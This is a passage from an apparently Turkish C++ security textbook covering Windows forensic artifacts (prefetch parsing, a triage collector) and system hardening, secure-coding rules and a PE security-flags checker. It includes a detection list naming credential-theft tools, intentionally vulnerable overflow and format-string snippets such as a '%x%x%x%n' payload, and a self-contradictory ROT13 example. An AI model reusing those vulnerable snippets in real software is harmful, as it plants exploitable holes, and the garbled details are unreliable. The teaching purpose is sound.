    // Ek bilgi
    std::cout << "\n-- Forensic Ipuclari --" << std::endl;
    std::cout << "  Event 4688 + CommandLine audit:" << std::endl;
    std::cout << "    gpedit.msc → Computer Config → Admin Templates →" << std::endl;
    std::cout << "    System → Audit Process Creation → Include command line" << std::endl;
    std::cout << "  Sysmon kurulumu: sysmon.exe -accepteula -i sysmonconfig.xml" << std::endl;
    
    return 0;
}
```

---

## 28.3 — Prefetch Analizi

### 🔬 Teknik Derinlik

```
Prefetch Dosyası Yapısı (Windows 10, v30):

C:\Windows\Prefetch\NOTEPAD.EXE-D87F2B62.pf
                    ╰─ EXE adı  ╯ ╰─ hash ─╯

Header (84 byte):
  Offset  Boyut  Alan
  0x00    4      Signature (0x41434353 = "SCCA")
  0x04    4      Versiyon (0x1E = v30 Win10)
  0x0C    4      Dosya boyutu
  0x10    60     Executable adı (Unicode, 30 wchar)
  0x4C    4      Path hash
  0x50    4      Çalıştırma sayısı (run count)
  0x80    8×8    Son 8 çalıştırma zamanı (FILETIME)

Section D: Dosya referansları
  → Program çalışırken okunan tüm dosyalar listesi
  → DLL'ler, config dosyaları, font dosyaları...

Forensic Değeri:
  ✓ Program çalıştırıldı mı? → Prefetch dosyası varsa EVET
  ✓ Kaç kez çalıştırıldı? → Run count
  ✓ Ne zaman çalıştırıldı? → Son 8 çalıştırma zamanı
  ✓ Hangi dosyalara erişti? → Dosya referans listesi
  ✓ Hangi dizinden çalıştırıldı? → Volume bilgisi
```

### 📌 Mini Örnek: Prefetch Parser

```cpp
// prefetch_parser.cpp
// Derleme: cl /EHsc /W4 /std:c++17 prefetch_parser.cpp
// Çalıştırma: Yönetici olarak (C:\Windows\Prefetch erişimi)

#include <Windows.h>
#include <iostream>
#include <iomanip>
#include <fstream>
#include <vector>
#include <string>
#include <filesystem>
#include <algorithm>
#include <cstdint>

namespace fs = std::filesystem;

#pragma pack(push, 1)
struct PrefetchHeader {
    uint32_t signature;      // 0x41434353 "SCCA"
    uint32_t version;
    uint32_t unknown1;
    uint32_t fileSize;
    wchar_t  executableName[30];
    uint32_t pathHash;
    uint32_t unknown2;       // padding
};
#pragma pack(pop)

struct PrefetchInfo {
    std::wstring execName;
    std::wstring filePath;
    uint32_t     version;
    uint32_t     runCount;
    uint64_t     lastRunTime;  // FILETIME
    bool         valid;
};

// FILETIME'ı okunabilir string'e çevir
std::string FileTimeToString(uint64_t ft) {
    FILETIME filetime;
    filetime.dwLowDateTime  = static_cast<DWORD>(ft);
    filetime.dwHighDateTime = static_cast<DWORD>(ft >> 32);
    
    SYSTEMTIME st;
    FileTimeToSystemTime(&filetime, &st);
    
    char buf[64];
    snprintf(buf, sizeof(buf), "%04d-%02d-%02d %02d:%02d:%02d",
             st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond);
    return buf;
}

PrefetchInfo ParsePrefetch(const fs::path& path) {
    PrefetchInfo info = {};
    info.filePath = path.wstring();
    
    std::ifstream file(path, std::ios::binary);
    if (!file) { info.valid = false; return info; }
    
    // Dosya boyutu kontrolü
    file.seekg(0, std::ios::end);
    auto fileSize = file.tellg();
    file.seekg(0);
    
    if (fileSize < sizeof(PrefetchHeader) + 100) {
        info.valid = false;
        return info;
    }
    
    // Tüm dosyayı oku
    std::vector<uint8_t> data(static_cast<size_t>(fileSize));
    file.read(reinterpret_cast<char*>(data.data()), fileSize);
    
    // Header parse
    auto* hdr = reinterpret_cast<PrefetchHeader*>(data.data());
    
    // Signature kontrolü
    // Not: Win10 prefetch dosyaları MAM ile sıkıştırılmış olabilir
    if (hdr->signature == 0x41434353) { // "SCCA"
        info.valid = true;
        info.version = hdr->version;
        info.execName = std::wstring(hdr->executableName, 
                         wcsnlen(hdr->executableName, 30));
        
        // Version'a göre run count offset
        // v30 (Win10): offset 0xD0
        // v26 (Win8.1): offset 0xD0
        // v23 (Win7): offset 0x98
        size_t runCountOffset = 0;
        size_t lastRunOffset = 0;
        
        if (hdr->version >= 0x1E) {      // v30 (Win10)
            runCountOffset = 0xD0;
            lastRunOffset = 0x80;
        } else if (hdr->version >= 0x1A) { // v26 (Win8)
            runCountOffset = 0xD0;
            lastRunOffset = 0x80;
        } else {                            // v23 (Win7) / v17 (XP)
            runCountOffset = 0x98;
            lastRunOffset = 0x78;
        }
        
        if (runCountOffset + 4 <= data.size()) {
            info.runCount = *reinterpret_cast<uint32_t*>(data.data() + runCountOffset);
        }
        if (lastRunOffset + 8 <= data.size()) {
            info.lastRunTime = *reinterpret_cast<uint64_t*>(data.data() + lastRunOffset);
        }
    } else if (data.size() >= 8 && data[0] == 0x4D && data[1] == 0x41 && data[2] == 0x4D) {
        // MAM compressed (Win10) — decompress gerekli
        info.valid = false;
        info.execName = path.stem().wstring();
        // Gerçek implementasyonda DecompressBuffer(COMPRESSION_FORMAT_XPRESS_HUFF) kullanılır
    }
    
    return info;
}

int main() {
    std::cout << "=== Prefetch Parser ===" << std::endl;
    
    fs::path prefetchDir = "C:\\Windows\\Prefetch";
    
    if (!fs::exists(prefetchDir)) {
        std::cerr << "  Prefetch dizini bulunamadi!" << std::endl;
        std::cerr << "  (Yonetici olarak calistirin)" << std::endl;
        return 1;
    }
    
    std::vector<PrefetchInfo> results;
    
    for (auto& entry : fs::directory_iterator(prefetchDir)) {
        if (entry.path().extension() == ".pf") {
            auto info = ParsePrefetch(entry.path());
            results.push_back(info);
        }
    }
    
    // Son çalıştırma zamanına göre sırala
    std::sort(results.begin(), results.end(),
              [](auto& a, auto& b) { return a.lastRunTime > b.lastRunTime; });
    
    // Sonuçları göster
    std::cout << "\n  " << results.size() << " prefetch dosyasi bulundu." << std::endl;
    std::cout << "\n  " << std::left << std::setw(32) << "Program" 
              << std::setw(8) << "Sayi"
              << "Son Calistirma" << std::endl;
    std::cout << "  " << std::string(60, '-') << std::endl;
    
    int shown = 0;
    for (auto& info : results) {
        if (shown >= 30) break;
        
        // İsmi narrow'a çevir (konsol uyumu)
        std::string name(info.execName.begin(), info.execName.end());
        // Null ve garip karakter temizle
        name.erase(std::remove(name.begin(), name.end(), '\0'), name.end());
        if (name.empty()) continue;
        
        std::cout << "  " << std::left << std::setw(32) << name.substr(0, 30)
                  << std::setw(8) << info.runCount;
        
        if (info.lastRunTime > 0) {
            std::cout << FileTimeToString(info.lastRunTime);
        } else {
            std::cout << "(bilinmiyor)";
        }
        std::cout << std::right << std::endl;
        shown++;
    }
    
    // Forensic ipuçları
    std::cout << "\n-- Forensic Onemi --" << std::endl;
    std::cout << "  → Prefetch = program CALISTIRILDI kaniti" << std::endl;
    std::cout << "  → Silinen EXE bile prefetch'te iz birakir" << std::endl;
    std::cout << "  → malware.exe.pf varsa → o program bu makinede calisti!" << std::endl;
    std::cout << "  → Run count + timestamps ile timeline olusturulabilir" << std::endl;
    
    return 0;
}
```

---

## 28.4 — Shimcache ve Amcache

### 🔬 Teknik Derinlik

```
Shimcache (AppCompatCache):
  Konum: SYSTEM hive → ControlSet001\Control\Session Manager\AppCompatCache
  İçerik: Dosya yolu + son değiştirme zamanı + boyut
  Özellik: Program ÇALIŞMASA bile (sadece dosya META verisine dokunulsa) kaydedilir
  Forensic: "Bu dosya bu sistemde görüldü" kanıtı
  
  Parse: Registry binary blob — Windows sürümüne göre format değişir
  Araçlar: Eric Zimmerman'ın AppCompatCacheParser'ı

Amcache (Amcache.hve):
  Konum: C:\Windows\appcompat\Programs\Amcache.hve
  İçerik: SHA-1 hash, dosya boyutu, PE metadata, publisher, ilk çalışma
  Özellik: Program ÇALIŞTIĞINDA kaydedilir (daha güçlü kanıt)
  Forensic: "Bu dosya bu sistemde çalıştırıldı + SHA-1 hash'i şuydu"
  
  Parse: Registry hive formatı — offline registry okuma gerekir
  
Karşılaştırma:
  Shimcache: "Dosya görüldü" (çalışmamış olabilir)
  Amcache:   "Dosya çalıştırıldı" + hash (daha güçlü)
  Prefetch:  "Dosya çalıştırıldı" + kaç kez + ne zaman + neye erişti (en detaylı)
```

---

## 28.5 — Registry Forensic Artifact'leri

### 🔬 Teknik Derinlik

```
UserAssist (NTUSER.DAT):
  Konum: HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist
  Özellik: GUI ile çalıştırılan programlar (ROT13 ile encode edilmiş!)
  İçerik: Run count + focus time + son çalıştırma zamanı
  
  ROT13 decode örneği:
    HRZR → PURE (P→C, U→H, R→E, E→R → yanılma, ROT13: H→U, R→E, Z→M, R→E = HEME değil)
    Aslında: {CEBFF5CD...}\Qrfxgbc → Desktop (ROT13)

ShellBags (USRCLASS.DAT / NTUSER.DAT):
  Konum: HKCU\Software\Classes\Local Settings\Software\Microsoft\Windows\Shell\Bags
  Özellik: Explorer'da görüntülenen TÜMAN klasörler — silinmiş olanlar dahil!
  Forensic: "Kullanıcı bu klasörü AÇTI" kanıtı
  
MRU (Most Recently Used):
  Konum: HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RecentDocs
  Özellik: Son açılan dosyalar
  
Run/RunOnce:
  Konum: HKLM/HKCU\Software\Microsoft\Windows\CurrentVersion\Run
  Özellik: Persistence mekanizması — startup'ta çalışacak programlar
  Forensic: Malware persistence tespiti!
```

---

## 28.6 — 🏭 Proje: Forensic Triage Collector

```cpp
// triage_collector.cpp
// Derleme: cl /EHsc /W4 /std:c++17 triage_collector.cpp Wevtapi.lib Advapi32.lib
// Çalıştırma: Yönetici olarak

#include <Windows.h>
#include <winevt.h>
#include <iostream>
#include <fstream>
#include <string>
#include <vector>
#include <filesystem>
#include <iomanip>
#include <chrono>
#include <sstream>

#pragma comment(lib, "Wevtapi.lib")
#pragma comment(lib, "Advapi32.lib")

namespace fs = std::filesystem;

class TriageCollector {
    std::ofstream report_;
    int findingCount_ = 0;
    
    void Log(const std::string& msg) {
        report_ << msg << std::endl;
        std::cout << msg << std::endl;
    }
    
    void Finding(const std::string& category, const std::string& detail) {
        findingCount_++;
        std::string msg = "  [" + std::to_string(findingCount_) + "] [" + category + "] " + detail;
        Log(msg);
    }
    
public:
    bool Start(const std::string& outputPath) {
        report_.open(outputPath);
        if (!report_) return false;
        
        auto now = std::chrono::system_clock::now();
        auto time = std::chrono::system_clock::to_time_t(now);
        
        Log("=== Forensic Triage Report ===");
        Log("Tarih: " + std::string(std::ctime(&time)));
        
        char compName[256]; DWORD size = 256;
        GetComputerNameA(compName, &size);
        Log("Bilgisayar: " + std::string(compName));
        
        char userName[256]; size = 256;
        GetUserNameA(userName, &size);
        Log("Kullanici: " + std::string(userName));
        
        return true;
    }
    
    // 1. Persistence kontrolleri
    void CheckPersistence() {
        Log("\n--- PERSISTENCE KONTROLLERI ---");
        
        // Run keys
        const char* runKeys[] = {
            "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
            "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce",
        };
        
        HKEY roots[] = { HKEY_LOCAL_MACHINE, HKEY_CURRENT_USER };
        const char* rootNames[] = { "HKLM", "HKCU" };
        
        for (int r = 0; r < 2; r++) {
            for (auto* key : runKeys) {
                HKEY hKey;
                if (RegOpenKeyExA(roots[r], key, 0, KEY_READ, &hKey) == ERROR_SUCCESS) {
                    char valueName[256], valueData[1024];
                    DWORD nameSize, dataSize, type;
                    
                    for (DWORD i = 0; ; i++) {
                        nameSize = sizeof(valueName);
                        dataSize = sizeof(valueData);
                        if (RegEnumValueA(hKey, i, valueName, &nameSize, nullptr,
                                          &type, reinterpret_cast<LPBYTE>(valueData), 
                                          &dataSize) != ERROR_SUCCESS) break;
                        
                        Finding("PERSISTENCE", 
                                std::string(rootNames[r]) + "\\" + key + 
                                " → " + valueName + " = " + valueData);
                    }
                    RegCloseKey(hKey);
                }
            }
        }
        
        // Scheduled Tasks (basit kontrol)
        Log("  Scheduled Tasks: schtasks /query komutuyla kontrol edin");
    }
    
    // 2. Prefetch tarama
    void CheckPrefetch() {
        Log("\n--- PREFETCH ANALIZI ---");
        
        fs::path pfDir = "C:\\Windows\\Prefetch";
        if (!fs::exists(pfDir)) {
            Log("  Prefetch dizini erisilemedi");
            return;
        }
        
        // Şüpheli program isimleri
        std::vector<std::string> suspicious = {
            "MIMIKATZ", "PSEXEC", "PROCDUMP", "LAZAGNE",
            "BLOODHOUND", "SHARPHOUND", "RUBEUS", "CERTUTIL",
            "POWERSHELL_ISE", "MSHTA", "WSCRIPT", "CSCRIPT",
            "RUNDLL32", "REGSVR32", "MSBUILD"
        };
        
        int pfCount = 0;
        for (auto& entry : fs::directory_iterator(pfDir)) {
            if (entry.path().extension() == ".pf") {
                pfCount++;
                std::string name = entry.path().stem().string();
                
                // Uppercase dönüşüm
                std::string upper = name;
                std::transform(upper.begin(), upper.end(), upper.begin(), ::toupper);
                
                for (auto& s : suspicious) {
                    if (upper.find(s) != std::string::npos) {
                        Finding("SUSPICIOUS_EXEC", "Prefetch: " + name);
                    }
                }
            }
        }
        Log("  Toplam prefetch dosyasi: " + std::to_string(pfCount));
    }
    
    // 3. Yeni servis kontrolleri (Event 7045)
    void CheckNewServices() {
        Log("\n--- YENI SERVIS KONTROLLERI (Event 7045) ---");
        
        EVT_HANDLE hQuery = EvtQuery(nullptr, L"System",
            L"*[System[EventID=7045]]",
            EvtQueryChannelPath | EvtQueryReverseDirection);
        
        if (!hQuery) {
            Log("  System log acilamadi");
            return;
        }
        
        EVT_HANDLE events[5];
        DWORD returned;
        int count = 0;
        
        while (count < 10 && EvtNext(hQuery, 5, events, 1000, 0, &returned)) {
            for (DWORD i = 0; i < returned && count < 10; i++) {
                Finding("NEW_SERVICE", "Servis kurulumu tespit edildi (Event 7045)");
                EvtClose(events[i]);
                count++;
            }
        }
        
        if (count == 0) Log("  Yeni servis kurulumu bulunamadi ✓");
        EvtClose(hQuery);
    }
    
    // 4. Başarısız giriş denemeleri (brute-force)
    void CheckFailedLogons() {
        Log("\n--- BASARISIZ GIRIS DENEMELERI (Event 4625) ---");
        
        EVT_HANDLE hQuery = EvtQuery(nullptr, L"Security",
            L"*[System[EventID=4625]]",
            EvtQueryChannelPath | EvtQueryReverseDirection);
        
        if (!hQuery) {
            Log("  Security log acilamadi (Yonetici gerekli)");
            return;
        }
        
        EVT_HANDLE events[10];
        DWORD returned;
        int count = 0;
        
        if (EvtNext(hQuery, 10, events, 1000, 0, &returned)) {
            for (DWORD i = 0; i < returned; i++) {
                count++;
                EvtClose(events[i]);
            }
        }
        
        if (count == 0) Log("  Basarisiz giris yok ✓");
        else {
            Finding("BRUTE_FORCE", 
                    std::to_string(count) + "+ basarisiz giris denemesi");
        }
        
        EvtClose(hQuery);
    }
    
    void Finish() {
        Log("\n--- SONUC ---");
        Log("Toplam bulgu: " + std::to_string(findingCount_));
        report_.close();
    }
};

int main() {
    std::cout << "=== Forensic Triage Collector ===" << std::endl;
    
    TriageCollector collector;
    if (!collector.Start("triage_report.txt")) {
        std::cerr << "  Rapor dosyasi olusturulamadi!" << std::endl;
        return 1;
    }
    
    collector.CheckPersistence();
    collector.CheckPrefetch();
    collector.CheckNewServices();
    collector.CheckFailedLogons();
    collector.Finish();
    
    std::cout << "\n  Rapor kaydedildi: triage_report.txt" << std::endl;
    return 0;
}
```

---

## 28.7 — Bölüm Özeti

| Artifact | Konum | Kanıt Gücü | Araç |
|----------|-------|------------|------|
| **Prefetch** | C:\Windows\Prefetch | Çalıştırıldı + kaç kez + ne zaman | PECmd, bizim parser |
| **Amcache** | Amcache.hve | Çalıştırıldı + SHA-1 hash | AmcacheParser |
| **Shimcache** | Registry (SYSTEM) | Dosya görüldü (çalışmamış olabilir) | AppCompatCacheParser |
| **Event Log** | *.evtx | Giriş, process, servis olayları | EvtQuery, bizim reader |
| **UserAssist** | NTUSER.DAT | GUI programları + run count | ROT13 decode |
| **ShellBags** | USRCLASS.DAT | Açılan klasörler (silinmişler dahil) | ShellBagsExplorer |
| **Run keys** | Registry | Persistence mekanizmaları | bizim triage |

| Proje | Teknik | Perspektif |
|-------|--------|-----------|
| `event_log_reader.cpp` | EvtQuery ile Security + Sysmon event okuma | Forensic — olay analizi |
| `prefetch_parser.cpp` | Binary .pf dosya parse, run count + timestamp | Forensic — çalıştırma kanıtı |
| `triage_collector.cpp` | Persistence + prefetch + event triage raporu | Forensic — otomatik toplama |

---

## 📝 Bölüm Sonu Ödevi

### Ödev 1: "Timeline Generator" (Orta)
Prefetch, event log ve dosya system timestamps'lerini birleştirerek kronolojik timeline oluşturan araç:
- Her olayı `[ZAMAN] [KAYNAK] [DETAY]` formatında sırala
- CSV çıktısı (Excel'de açılabilir)
- Filtreleme: tarih aralığı, kaynak tipi

### Ödev 2: "UserAssist Decoder" (Orta)
Registry'den UserAssist verilerini okuyan ve ROT13 decode eden araç:
- HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist
- Her alt key'deki GUID klasörünü gez
- ROT13 decode → program adı
- Run count + focus time + son çalışma zamanı

### Ödev 3: "Incident Responder Toolkit" (İleri — Part V Checkpoint)
Tam forensic triage aracı:
- Prefetch analizi (şüpheli program tespiti)
- Event log analizi (4624/4625/4688/7045)
- Persistence kontrolü (Run, Services, Scheduled Tasks)
- Ağ bağlantıları (GetTcpTable)
- Tüm çıktıyı AES-GCM ile şifrelenmiş JSON'a kaydet (Bölüm 22)

---

*Sonraki Bölüm: **Bölüm 29 — Sistem Güçlendirme: Hardening, Attack Surface Reduction ve Güvenli Kod Yazımı***


# BÖLÜM 29: Sistem Güçlendirme — Hardening, Attack Surface Reduction ve Güvenli Kod Yazımı

**Yazar:** Berkehan Arda ÖZDEMİR (2250356014)

---

> *"Güvenlik, bir ürün değil bir süreçtir. Tek bir patch her şeyi düzeltmez — ama tek bir açık her şeyi yıkabilir."*

---

## 29.0 — Bu Bölümde Ne Öğreneceksin?

> **Ön Koşullar:** Bölüm 4 (Stack — DEP/ASLR/CFG), 8 (Windows API), 19 (RAII), 23 (Error Handling), 24 (EDR Mimarisi)

- Windows **hardening** checklist'i: ne kapatılmalı, ne açılmalı
- **Attack Surface Reduction (ASR)** kuralları ve Group Policy konfigürasyonu
- **Güvenli C++ kod yazım** kuralları: buffer overflow, integer overflow, format string, use-after-free
- **Compiler güvenlik bayrakları**: /GS, /DYNAMICBASE, /NXCOMPAT, /GUARD:CF, /CETCOMPAT
- **Secure SDLC**: threat modeling, code review, fuzzing
- Kendi kodunuzda güvenlik açığı arayan **statik analiz** aracı yazacaksınız

> [!NOTE] **Modern C++ Disiplini**
> Bu bölüm, kitaptaki en önemli disiplin bölümüdür. Buradaki kurallar sadece güvenlik projeleri için değil, yazdığınız HER C++ kodu için geçerlidir.

---

## 29.1 — Windows Hardening Checklist

### 🔬 Teknik Derinlik

```
Windows 10/11 Hardening Checklist:

═══ İŞLETİM SİSTEMİ ═══

[✓] Güncellemeler      → Windows Update otomatik açık
[✓] BitLocker          → Disk şifreleme etkin (TPM + PIN)
[✓] Secure Boot        → UEFI Secure Boot aktif
[✓] HVCI               → Hypervisor Code Integrity açık
[✓] Credential Guard   → VBS ile credential koruması
[✓] UAC                → En yüksek seviyede (Always Notify)
[✓] AppLocker/WDAC     → Sadece bilinen EXE'lere izin ver
[✓] LSA Protection     → lsass.exe PPL (Protected Process Light)
[✓] SAM uzak erişim    → Devre dışı (Remote SAM enumeration off)

═══ AĞ ═══

[✓] Firewall           → Windows Firewall açık, varsayılan DENY
[✓] SMBv1              → Devre dışı (WannaCry vektörü!)
[✓] NetBIOS            → Devre dışı (bilgi sızıntısı)
[✓] LLMNR              → Devre dışı (MITM vektörü)
[✓] PowerShell         → Constrained Language Mode veya kısıtla
[✓] RDP                → NLA zorunlu, MFA ekle veya kapat
[✓] WinRM              → Gerekmiyorsa kapat

═══ AUDIT ═══

[✓] Sysmon             → Kurulu (detaylı process/network/file logging)
[✓] Command Line audit → Event 4688 command line capture aktif
[✓] PowerShell logging → Script Block Logging + Transcription
[✓] Enhanced audit     → Object Access, Logon events aktif

═══ UYGULAMA ═══

[✓] ASLR               → Sistem genelinde zorunlu
[✓] DEP                 → OptIn → AlwaysOn (tüm process'ler)
[✓] CFG                 → Compiler + OS desteği aktif
[✓] CET                 → CPU destekliyorsa aktif
[✓] ASR kuralları       → Microsoft Defender ASR etkin
```

---

## 29.2 — Attack Surface Reduction (ASR) Kuralları

### 🔬 Teknik Derinlik

```
Microsoft Defender ASR Kuralları (Group Policy / Intune):

Kural                                          GUID                  Etki
─────────────────────────────────────         ──────────────────     ──────────────
Office'ten child process başlatmayı engelle    D4F940AB-401B-...     Macro→cmd.exe engeli
Office'ten executable oluşturmayı engelle      3B576869-A4EC-...     Macro→malware.exe engeli
PSExec/WMI'den process oluşturmayı engelle     D1E49AAC-8F56-...     Lateral movement engeli
USB'den güvenilmeyen process çalıştırmayı      B2B3F03D-6A65-...     USB saldırı engeli
E-postadan gelen script'leri engelle           BE9BA2D9-53EA-...     Phishing engeli
Obfuscated script'leri engelle                 5BEB7EFE-FD9A-...     PowerShell obf. engeli
Credential stealing'i engelle                  9E6C4E1F-7D60-...     LSASS koruması

Etkinleştirme (PowerShell, admin):
  Set-MpPreference -AttackSurfaceReductionRules_Ids <GUID> `
                   -AttackSurfaceReductionRules_Actions Enabled

Audit modu (engellemeden logla):
  Set-MpPreference -AttackSurfaceReductionRules_Ids <GUID> `
                   -AttackSurfaceReductionRules_Actions AuditMode
```

---

## 29.3 — Güvenli C++ Kod Yazım Kuralları

### 🔬 Teknik Derinlik

```cpp
// ═══════════════════════════════════════════════════════
// KURAL 1: Buffer Overflow Engelleme
// ═══════════════════════════════════════════════════════

// KÖTÜ:
char buf[256];
strcpy(buf, userData);        // userData 256'dan büyükse → OVERFLOW
gets(buf);                    // ASLA kullanma — kaldırıldı (C11)
sprintf(buf, "%s", userData); // Boyut kontrolü yok

// İYİ:
std::string buf = userData;           // std::string otomatik yönetir
strncpy_s(buf, sizeof(buf), src, _TRUNCATE);  // Boyut sınırlı
snprintf(buf, sizeof(buf), "%s", userData);    // Boyut sınırlı
std::array<char, 256> safeBuf{};               // Stack buffer + boyut bilgisi
```

```cpp
// ═══════════════════════════════════════════════════════
// KURAL 2: Integer Overflow Kontrolü
// ═══════════════════════════════════════════════════════

// KÖTÜ:
size_t count = GetUserInput();
size_t totalSize = count * sizeof(Element);  // count büyükse → OVERFLOW → küçük alloc!
auto* arr = static_cast<Element*>(malloc(totalSize));
// Az bellek ayrıldı ama count kadar yazılıyor → HEAP OVERFLOW!

// İYİ:
size_t count = GetUserInput();
if (count > MAX_ELEMENTS) return ERROR_TOO_LARGE;

// Overflow kontrolü
size_t totalSize;
if (__builtin_mul_overflow(count, sizeof(Element), &totalSize)) {  // GCC/Clang
    return ERROR_OVERFLOW;
}
// MSVC alternatifi:
if (FAILED(SizeTMult(count, sizeof(Element), &totalSize))) {       // intsafe.h
    return ERROR_OVERFLOW;
}
auto arr = std::make_unique<Element[]>(count);  // RAII + exception on failure
```

```cpp
// ═══════════════════════════════════════════════════════
// KURAL 3: Format String Saldırısı Engelleme
// ═══════════════════════════════════════════════════════

// KÖTÜ:
printf(userInput);           // userInput "%x%x%x%n" ise → stack leak + write!
fprintf(logFile, userInput); // Aynı sorun

// İYİ:
printf("%s", userInput);     // Format string SABİT, veri parametre
std::cout << userInput;      // C++ stream — format string sorunu YOK
std::format("{}", userInput); // C++20 — type-safe formatting
```

```cpp
// ═══════════════════════════════════════════════════════
// KURAL 4: Use-After-Free Engelleme (RAII ile)
// ═══════════════════════════════════════════════════════

// KÖTÜ:
Widget* w = new Widget();
ProcessWidget(w);
delete w;
w->DoSomething();  // USE-AFTER-FREE → UB → exploit!

// İYİ:
auto w = std::make_unique<Widget>();
ProcessWidget(w.get());
// w scope sonunda otomatik silinir
// Silindikten sonra erişim derleyici tarafından engellenir

// Shared ownership gerekiyorsa:
auto w = std::make_shared<Widget>();
auto ref = std::weak_ptr(w);  // Dangling tespiti
if (auto locked = ref.lock()) {
    locked->DoSomething();  // Güvenli — nesne hâlâ yaşıyor
}
```

```cpp
// ═══════════════════════════════════════════════════════
// KURAL 5: TOCTOU (Time-of-Check-Time-of-Use) Engelleme
// ═══════════════════════════════════════════════════════

// KÖTÜ:
if (FileExists("config.txt")) {     // CHECK
    // Burada saldırgan dosyayı symlink'e çevirebilir!
    ReadFile("config.txt", ...);     // USE — farklı dosya okunabilir!
}

// İYİ:
HANDLE h = CreateFile("config.txt", GENERIC_READ, 0, ...);  // Aç ve kilitle
if (h != INVALID_HANDLE_VALUE) {
    ReadFile(h, ...);  // Aynı handle — TOCTOU yok
    CloseHandle(h);
}
// Veya RAII ile:
WinHandle h(CreateFile(...));
if (h) ReadFile(h.Get(), ...);
```

> [!CAUTION] **UB Tehlikesi: Signed Integer Overflow**
> C/C++'ta signed integer overflow **Undefined Behavior**'dur. Derleyici `x + 1 > x`'in her zaman true olduğunu varsayabilir ve overflow kontrolünü optimize edip silebilir. Unsigned overflow ise wrapping (modular arithmetic) olarak tanımlıdır.

---

## 29.4 — Compiler Güvenlik Bayrakları

### 🔬 MSVC Güvenlik Konfigürasyonu

```
MSVC Güvenlik Bayrakları (cl.exe):

Bayrak                  Ne Yapar                               Maliyet
──────                  ──────────                            ────────
/GS                     Stack buffer overrun detection         <1%
                        (stack cookie / canary)

/DYNAMICBASE            ASLR (Address Space Layout Rand.)      ~0%
                        (base adres rastgele)

/NXCOMPAT               DEP (Data Execution Prevention)        ~0%
                        (stack/heap çalıştırılamaz)

/GUARD:CF               Control Flow Guard                     ~2%
                        (indirect call hedef doğrulama)

/CETCOMPAT              CET Shadow Stack (Intel CET)           ~1%
                        (ROP koruması, HW destekli)

/SDL                    Security Development Lifecycle checks  ~0%
                        (ek uyarılar, güvenli fonksiyonlar)

/analyze                Statik kod analizi (build-time)        Uzun build
                        (buffer overflow, null deref, leak)

/RTCs /RTCu             Runtime checks (debug only)            Çok yüksek
                        (stack frame, uninitialized var)

═══ Önerilen Üretim Derleme Komutu ═══

cl /EHsc /W4 /WX /std:c++17 /O2 ^
   /GS /DYNAMICBASE /NXCOMPAT /GUARD:CF /CETCOMPAT ^
   /SDL /D_FORTIFY_SOURCE=2 ^
   main.cpp /link /SUBSYSTEM:CONSOLE

Linker Bayrakları:
  /HIGHENTROPYVA        64-bit ASLR ile yüksek entropi
  /INTEGRITYCHECK       Binary imza kontrolü
  /SAFESEH              Güvenli exception handler tablosu (x86)
```

### 📌 Mini Örnek: Güvenlik Bayrakları Kontrolcüsü

```cpp
// security_flags_checker.cpp
// Derleme: cl /EHsc /W4 /std:c++17 security_flags_checker.cpp
// Bir PE dosyasının güvenlik bayraklarını kontrol eder

#include <Windows.h>
#include <iostream>
#include <iomanip>
#include <string>
#include <cstdint>

// RAII
class WinHandle {
    HANDLE h_;
public:
    explicit WinHandle(HANDLE h = INVALID_HANDLE_VALUE) : h_(h) {}
    ~WinHandle() { if (h_ != INVALID_HANDLE_VALUE && h_) CloseHandle(h_); }
    WinHandle(const WinHandle&) = delete;
    WinHandle& operator=(const WinHandle&) = delete;
    HANDLE Get() const { return h_; }
    bool IsValid() const { return h_ != INVALID_HANDLE_VALUE && h_ != nullptr; }
};

struct MappedView {
    void* base = nullptr;
    ~MappedView() { if (base) UnmapViewOfFile(base); }
};

void PrintFlag(const char* name, bool enabled, bool critical = false) {
    std::cout << "  " << std::left << std::setw(35) << name;
    if (enabled) std::cout << "[ETKIN ✓]";
    else if (critical) std::cout << "[EKSIK ✗✗ KRITIK!]";
    else std::cout << "[DEVRE DISI ✗]";
    std::cout << std::right << std::endl;
}

int main(int argc, char* argv[]) {
    std::cout << "=== PE Security Flags Checker ===" << std::endl;
    
    const char* target = (argc > 1) ? argv[1] : "C:\\Windows\\System32\\notepad.exe";
    std::cout << "  Hedef: " << target << std::endl;
    
    // PE dosyasını aç
    WinHandle hFile(CreateFileA(target, GENERIC_READ, FILE_SHARE_READ,
                                 nullptr, OPEN_EXISTING, 0, nullptr));
    if (!hFile.IsValid()) {
        std::cerr << "  Dosya acilamadi!" << std::endl;
        return 1;
    }
    
    WinHandle hMapping(CreateFileMappingA(hFile.Get(), nullptr, PAGE_READONLY, 0, 0, nullptr));
    if (!hMapping.IsValid()) return 1;
    
    MappedView view;
    view.base = MapViewOfFile(hMapping.Get(), FILE_MAP_READ, 0, 0, 0);
    if (!view.base) return 1;
    
    auto* base = static_cast<uint8_t*>(view.base);
    auto* dos = reinterpret_cast<IMAGE_DOS_HEADER*>(base);
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) {
        std::cerr << "  Gecersiz PE dosyasi!" << std::endl;
        return 1;
    }
    
    auto* nt = reinterpret_cast<IMAGE_NT_HEADERS*>(base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return 1;
    
    auto& opt = nt->OptionalHeader;
    auto dllChars = opt.DllCharacteristics;
    
    std::cout << "\n-- PE Guvenlik Bayraklari --" << std::endl;
    
    // DllCharacteristics bayrakları
    PrintFlag("ASLR (DYNAMIC_BASE)", 
              dllChars & IMAGE_DLLCHARACTERISTICS_DYNAMIC_BASE, true);
    PrintFlag("High Entropy ASLR (64-bit)", 
              dllChars & IMAGE_DLLCHARACTERISTICS_HIGH_ENTROPY_VA);
    PrintFlag("DEP/NX (NX_COMPAT)", 
              dllChars & IMAGE_DLLCHARACTERISTICS_NX_COMPAT, true);
    PrintFlag("CFG (GUARD_CF)", 
              dllChars & IMAGE_DLLCHARACTERISTICS_GUARD_CF);
    PrintFlag("No SEH", 
              dllChars & IMAGE_DLLCHARACTERISTICS_NO_SEH);
    PrintFlag("Force Integrity (signed)", 
              dllChars & IMAGE_DLLCHARACTERISTICS_FORCE_INTEGRITY);
    PrintFlag("No Isolation", 
              dllChars & IMAGE_DLLCHARACTERISTICS_NO_ISOLATION);
    PrintFlag("No Bind", 
